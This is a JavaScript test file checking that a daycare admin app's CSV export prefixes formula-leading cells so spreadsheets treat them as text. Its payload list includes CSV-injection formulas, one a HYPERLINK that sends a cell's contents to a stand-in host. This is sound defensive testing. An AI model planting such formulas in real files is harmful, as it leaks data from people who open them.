/**
 * Admin centre-list CSV must not emit spreadsheet formulas.
 *
 * downloadAdminListCsv in src/components/admin-desk-page.tsx builds the file
 * by calling listCsv with these columns and this timezone. A centre owner
 * can save a name, city, or province that starts with a formula character.
 * These tests parse the file listCsv returns and require each of those cells
 * to stay text. They fail until the list CSV cell helper adds a leading
 * text prefix.
 */
import assert from "node:assert/strict";
import { test } from "node:test";
import { listCsv } from "../src/lib/phase0-desk.ts";

const ADMIN_COLUMNS = ["name", "city", "province", "claimStatus", "live"];

function adminListFile(rows) {
  return listCsv({
    flagOn: true,
    list: "admin-daycares",
    canViewHealth: false,
    columns: ADMIN_COLUMNS,
    rows: rows.map((row) => ({
      name: row.name,
      city: row.city,
      province: row.province,
      claimStatus: row.claimStatus,
      live: row.live ? "yes" : "no",
    })),
    timeZone: "America/Winnipeg",
    dateColumns: [],
  });
}

/** RFC-style parse of the bytes listCsv writes (BOM, CRLF, doubled quotes). */
function parseListCsv(body) {
  assert.equal(typeof body, "string");
  assert.equal(body.charCodeAt(0), 0xfeff);
  const text = body.slice(1);
  const rows = [];
  let row = [];
  let field = "";
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"') {
        if (text[i + 1] === '"') {
          field += '"';
          i += 1;
          continue;
        }
        quoted = false;
        continue;
      }
      field += ch;
      continue;
    }
    if (ch === '"') {
      quoted = true;
      continue;
    }
    if (ch === ",") {
      row.push(field);
      field = "";
      continue;
    }
    if (ch === "\r") continue;
    if (ch === "\n") {
      row.push(field);
      if (row.length > 1 || row[0] !== "") rows.push(row);
      row = [];
      field = "";
      continue;
    }
    field += ch;
  }
  if (field.length || row.length) {
    row.push(field);
    rows.push(row);
  }
  return rows;
}

function isFormulaText(value) {
  return /^[=+\-@\t\r]/.test(value) && !/^-?\d+(\.\d+)?$/.test(value);
}

/**
 * A formula-leading value must keep its text and gain one leading character
 * that is not itself a formula starter. Quoting the cell is not enough:
 * the check uses the value after CSV parsing.
 */
function assertTextCell(parsed, raw) {
  if (!isFormulaText(raw)) {
    assert.equal(parsed, raw);
    return;
  }
  assert.equal(isFormulaText(parsed), false, `parsed cell still starts a formula: ${JSON.stringify(parsed)}`);
  assert.equal(parsed.slice(1), raw, `prefix must keep the original text: ${JSON.stringify(parsed)}`);
}

const SIBLING = {
  name: "Oak & Pine, \"West\"",
  city: "Winnipeg",
  province: "MB",
  claimStatus: "approved",
  live: true,
};

test("admin list CSV keeps formula centre fields as text beside the other centres", () => {
  const payloads = [
    '=HYPERLINK("http://example.invalid/"&B3,"open")',
    "=B2",
    "=1+1",
    "+2+2",
    "-2+3",
    "@SUM(A1)",
    "\t=1+1",
    "\r=1+1",
    '=1+1,"next"',
  ];
  // name, city, and province are saved from the listing form. claimStatus is
  // copied by the same cell helper. live is only "yes" or "no" at the button.
  for (const payload of payloads) {
    for (const column of ["name", "city", "province", "claimStatus"]) {
      const crafted = {
        name: "Plain Centre",
        city: "Brandon",
        province: "MB",
        claimStatus: "waiting",
        live: false,
        [column]: payload,
      };
      const file = adminListFile([crafted, SIBLING]);
      assert.equal(file.ok, true);
      const rows = parseListCsv(file.body);
      assert.deepEqual(rows[0], ADMIN_COLUMNS);
      assert.equal(rows.length, 3);
      const index = ADMIN_COLUMNS.indexOf(column);
      assertTextCell(rows[1][index], payload);
      assert.equal(rows[1][4], "no");
      assert.equal(rows[2][0], SIBLING.name);
      assert.equal(rows[2][1], SIBLING.city);
      assert.equal(rows[2][2], SIBLING.province);
      assert.equal(rows[2][3], "approved");
      assert.equal(rows[2][4], "yes");
      for (const other of ["name", "city", "province", "claimStatus"]) {
        if (other === column) continue;
        assert.equal(rows[1][ADMIN_COLUMNS.indexOf(other)], crafted[other]);
      }
    }
  }
});

test("admin list CSV still exports ordinary names and numeric minus signs", () => {
  const file = adminListFile([
    { name: "Maple House", city: "Montréal", province: "QC", claimStatus: "approved", live: true },
    { name: "-12.50", city: "Room = 2", province: "NB", claimStatus: "declined", live: false },
  ]);
  assert.equal(file.ok, true);
  const rows = parseListCsv(file.body);
  assert.equal(rows[1][0], "Maple House");
  assert.equal(rows[1][1], "Montréal");
  assert.equal(rows[1][2], "QC");
  assert.equal(rows[1][4], "yes");
  assert.equal(rows[2][0], "-12.50");
  assert.equal(rows[2][1], "Room = 2");
});

test("a date column does not skip the formula prefix", () => {
  const payload = '=1+1&A2';
  const file = listCsv({
    flagOn: true,
    list: "admin-daycares",
    canViewHealth: false,
    columns: ["name", "joined"],
    rows: [
      { name: "Oak Centre", joined: "2026-11-11T18:30:00.000Z" },
      { name: payload, joined: payload },
    ],
    timeZone: "America/Winnipeg",
    dateColumns: ["joined"],
  });
  assert.equal(file.ok, true);
  const rows = parseListCsv(file.body);
  assert.equal(rows[1][0], "Oak Centre");
  assert.equal(rows[1][1], "2026-11-11");
  assertTextCell(rows[2][0], payload);
  assertTextCell(rows[2][1], payload);
});

test("list CSV stays off when the switch is off and writes no formula file", () => {
  const result = listCsv({
    flagOn: false,
    list: "admin-daycares",
    canViewHealth: false,
    columns: ADMIN_COLUMNS,
    rows: [{ name: "=1+1", city: "Winnipeg", province: "MB", claimStatus: "waiting", live: "yes" }],
    timeZone: "America/Winnipeg",
    dateColumns: [],
  });
  assert.deepEqual(result, { ok: false, reason: "flag_off" });
});
